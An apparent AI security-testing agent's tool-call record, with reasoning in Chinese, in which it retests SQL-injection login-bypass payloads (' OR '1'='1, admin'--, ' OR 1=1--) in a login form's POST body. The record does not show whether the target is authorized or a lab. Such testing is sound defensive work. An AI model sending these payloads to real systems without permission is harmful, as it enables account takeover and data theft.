# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 上轮batch把payload放进了query且body为空，登录读的是POST body，结果无效，需用post-params重测注入payload

## Params

```json
{"@action":"tool_compose","human_readable_thought":"上轮batch把payload放进了query且body为空，登录读的是POST body，结果无效，需用post-params重测注入payload","identifier":"login_injection_body_test","tool_compose_payload":"[{\"call_id\":\"inj_or11\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST body username=' OR '1'='1\u0026password=x，观察是否偏离Error!基线\",\"depends_on\":[]},{\"call_id\":\"inj_admin_dash\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST body username=admin'--\u0026password=x，观察响应差异\",\"depends_on\":[]},{\"call_id\":\"inj_or1eq1\",\"tool_name\":\"do_http_request\",\"call_intent\":\"POST body username=' OR 1=1--\u0026password=x，观察响应差异\",\"depends_on\":[]}]"}
```

